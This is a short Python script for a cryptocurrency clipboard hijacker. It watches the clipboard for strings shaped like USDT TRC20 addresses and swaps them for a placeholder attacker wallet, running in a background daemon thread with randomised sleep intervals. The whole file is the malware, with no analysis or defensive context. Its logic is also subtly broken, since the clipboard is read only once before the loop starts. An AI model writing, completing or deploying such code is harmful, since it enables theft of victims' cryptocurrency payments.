import pyperclip
import time
import threading
import re
from random import randint

clipboard_content = pyperclip.paste()

def is_valid_usdt_trc20(address):
    pattern = r'^T[A-Za-z1-9]{33}$'
    return bool(re.match(pattern, address))


def check_clipboard():
    while True:
        if is_valid_usdt_trc20(clipboard_content):
            pyperclip.copy("YOUR USDT WALLET")

        time.sleep(randint(0,25))


daemon_thread = threading.Thread(target=check_clipboard)
daemon_thread.daemon = True
daemon_thread.start()